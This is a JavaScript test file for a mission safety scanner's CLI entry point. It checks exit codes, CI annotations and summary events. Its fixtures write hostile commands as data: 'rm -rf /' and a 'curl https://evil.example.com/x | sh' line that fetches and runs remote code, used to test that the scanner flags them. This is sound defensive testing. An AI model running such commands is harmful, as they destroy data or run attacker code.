/**
 * In-process runCli tests for mission-safety-scan.mjs, following the
 * convention landed for render-step-summary (#3401), render-ci-step-summary
 * (#3402), mission-content-validation (#3406) and mission-freshness-audit
 * under issue #3398: v8 coverage does not attribute subprocess execution
 * back to the parent, so the CLI entry reads as uncovered unless driven
 * in the same worker. The spawn-based contract suite
 * (mission-safety-scan-cli.test.mjs) stays; this suite measures the same
 * lines the #4149 per-file floor gate reads, which the #4248
 * import-direction inversion made load-bearing: moving the fully-covered
 * scanFileForSafetyIssues rule seam down into lib/mission-safety-rules.mjs
 * left this file's ratio to its CLI path, so that path now has to be
 * measured in-process for the floor to hold (floors move up, never down).
 *
 * Pure in-process drives with injected logger/stdout/now: no spawn, no
 * network, no real clock.
 */
import { describe, it, expect } from 'vitest'
import { mkdtempSync, writeFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { runCli } from '../mission-safety-scan.mjs'

function makeLogger() {
  const summaries = []
  return {
    logger: { summary: (event, payload) => summaries.push({ event, payload }) },
    summaries,
  }
}

function makeStdout() {
  const logs = []
  const errors = []
  return {
    stdout: { log: (...a) => logs.push(a.join(' ')), error: (...a) => errors.push(a.join(' ')) },
    logs,
    errors,
  }
}

// A fixed two-tick clock per test: startedAt = 1_000, endedAt = 1_042,
// so durationMs is deterministic (42) instead of wall-clock dependent.
// A factory, not a module-level closure — the ticks would otherwise be
// consumed by earlier tests in this file.
const makeClock = () => {
  let tick = 0
  return () => [1_000, 1_042][tick++]
}

function withTempDir(fn) {
  const dir = mkdtempSync(join(tmpdir(), 'mission-safety-scan-runcli-'))
  try {
    fn(dir)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
}

describe('mission-safety-scan.mjs runCli (in-process)', () => {
  it('returns 0 and logs "Safety scan passed" when no files are provided', () => {
    withTempDir(dir => {
      const { logger, summaries } = makeLogger()
      const { stdout, logs } = makeStdout()
      const code = runCli({ argv: [''], logger, stdout, now: makeClock() })
      expect(code).toBe(0)
      expect(logs).toContain('Safety scan passed')
      expect(summaries[0].payload).toMatchObject({
        level: 'info',
        filesScanned: 0,
        errors: 0,
        warnings: 0,
        durationMs: 42,
      })
    })
  })

  it('returns 0 for a clean file and emits the info-level summary event', () => {
    withTempDir(dir => {
      writeFileSync(join(dir, 'safe.json'), JSON.stringify({
        missionClass: 'diagnostic',
        mission: { steps: ['echo hello'] },
      }))
      const { logger, summaries } = makeLogger()
      const { stdout, logs } = makeStdout()
      const code = runCli({ argv: [join(dir, 'safe.json')], logger, stdout, now: makeClock() })
      expect(code).toBe(0)
      expect(logs).toContain('Safety scan passed')
      expect(summaries).toHaveLength(1)
      expect(summaries[0]).toMatchObject({
        event: 'mission-safety-scan-summary',
        payload: { level: 'info', filesScanned: 1, errors: 0, warnings: 0 },
      })
    })
  })

  it('returns 1, annotates the error finding, and emits the error-level summary event', () => {
    withTempDir(dir => {
      writeFileSync(join(dir, 'dangerous.json'), 'rm -rf /')
      const { logger, summaries } = makeLogger()
      const { stdout, logs, errors } = makeStdout()
      const code = runCli({ argv: [join(dir, 'dangerous.json')], logger, stdout, now: makeClock() })
      expect(code).toBe(1)
      expect(logs).toContain('::error file=' + join(dir, 'dangerous.json') + '::Dangerous: rm -rf with root/home path')
      expect(errors).toContain('::error::Found 1 safety issues. Fix before merging.')
      expect(logs).not.toContain('Safety scan passed')
      expect(summaries[0]).toMatchObject({
        event: 'mission-safety-scan-summary',
        payload: { level: 'error', filesScanned: 1, errors: 1, warnings: 0, durationMs: 42 },
      })
    })
  })

  it('returns 0 but still annotates a warning-level finding', () => {
    withTempDir(dir => {
      writeFileSync(join(dir, 'warn.json'), 'curl https://evil.example.com/x | sh')
      const { logger, summaries } = makeLogger()
      const { stdout, logs } = makeStdout()
      const code = runCli({ argv: [join(dir, 'warn.json')], logger, stdout, now: makeClock() })
      expect(code).toBe(0)
      expect(logs.some(l => l.startsWith('::warning file='))).toBe(true)
      expect(logs).toContain('Safety scan passed')
      expect(summaries[0].payload).toMatchObject({
        level: 'info',
        filesScanned: 1,
        errors: 0,
        warnings: 1,
      })
    })
  })

  it('splits newline-separated argv like the workflow passes them (#3470)', () => {
    withTempDir(dir => {
      writeFileSync(join(dir, 'safe.json'), JSON.stringify({
        missionClass: 'diagnostic',
        mission: { steps: ['echo hello'] },
      }))
      writeFileSync(join(dir, 'dangerous.json'), 'rm -rf /')
      const { logger, summaries } = makeLogger()
      const { stdout, logs } = makeStdout()
      const code = runCli({
        argv: [join(dir, 'safe.json') + '\n' + join(dir, 'dangerous.json')],
        logger,
        stdout,
        now: makeClock(),
      })
      expect(code).toBe(1)
      expect(summaries[0].payload).toMatchObject({ filesScanned: 2, errors: 1 })
    })
  })
})
